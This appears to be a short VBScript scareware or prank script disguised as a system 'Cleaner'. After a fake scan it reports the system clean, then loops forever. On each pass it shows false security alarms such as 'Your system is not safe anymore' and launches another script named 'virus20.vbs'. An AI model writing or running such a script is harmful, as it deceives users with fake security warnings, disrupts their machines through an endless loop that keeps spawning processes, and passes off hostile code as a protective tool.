X=MsgBox("System clean startet...",1+64,"Cleaner")
Wscript.sleep 20000
X=MsgBox("No malware found, your system is clean",1+64,"Finished")
do
    X=MsgBox("An critical error expectet.",1+16,"Error")
    Wscript.sleep 10000
    X=MsgBox("Your system is not safe anymore",4.16,"System Error")
    Wscript.sleep 3000
    X=MsgBox("Wait for more information...",1+64,"Wait")
    Wscript.sleep 2000
    X=MsgBox("System cannot find malware",1+64,"System Error")
    Wscript.sleep 5000
    Set shell = CreateObject("WScript.shell")
    shell.run "virus20.vbs"
loop
    